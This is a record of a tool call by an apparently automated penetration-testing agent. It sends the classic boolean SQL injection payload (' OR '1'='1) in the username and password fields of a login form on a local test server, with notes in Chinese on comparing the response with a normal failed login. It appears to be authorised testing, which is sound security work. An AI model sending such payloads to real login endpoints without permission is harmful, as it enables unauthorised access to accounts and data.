# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比与普通失败响应差异；无差异则判定 login 无SQL注入","directly_call_identifier":"sqli_login_boolean_or","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' OR '1'='1\u0026password=' OR '1'='1","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/login"},"next_movements":[{"content":"登录参数单引号探测完成：无数据库错误关键词，正常回显 Invalid credentials","id":"sqli_login_quote","op":"done"},{"content":"登录参数布尔差异 payload 测试（' OR '1'='1 / ' AND '1'='2）","id":"sqli_login_boolean","op":"doing"}]}
```

